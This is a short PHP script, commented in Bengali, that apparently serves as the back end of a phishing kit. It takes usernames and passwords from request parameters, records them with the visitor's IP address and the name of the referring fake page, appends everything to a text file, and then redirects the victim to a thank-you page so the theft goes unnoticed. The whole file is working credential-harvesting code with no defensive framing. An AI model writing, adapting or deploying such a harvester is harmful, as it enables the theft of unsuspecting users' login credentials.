<?php
if ($_SERVER["REQUEST_METHOD"] == "GET") {
    // ডেটা সংগ্রহ করুন
    $username = $_GET['user'] ?? '';
    $password = $_GET['pass'] ?? '';
    
    // রেফারার থেকে HTML ফাইল নাম নিন
    $referer = $_SERVER['HTTP_REFERER'] ?? 'unknown.html';
    $html_file = basename($referer);
    
    // IP অ্যাড্রেস সংগ্রহ করুন
    $ip_address = $_SERVER['REMOTE_ADDR'];
    
    // ডেটা ফরম্যাট করুন
    $data = "================================\n";
    $data .= "HTML File: $html_file\n";
    $data .= "IP: $ip_address\n";
    $data .= "Username: $username\n";
    $data .= "Password: $password\n";
    $data .= "================================\n\n";
    
    // ফাইলে ডেটা সেভ করুন
    file_put_contents('test.txt', $data, FILE_APPEND);
    
    // ইউজারকে রিডাইরেক্ট করুন
   header("Location: thank-you.html");
    exit();
}
?>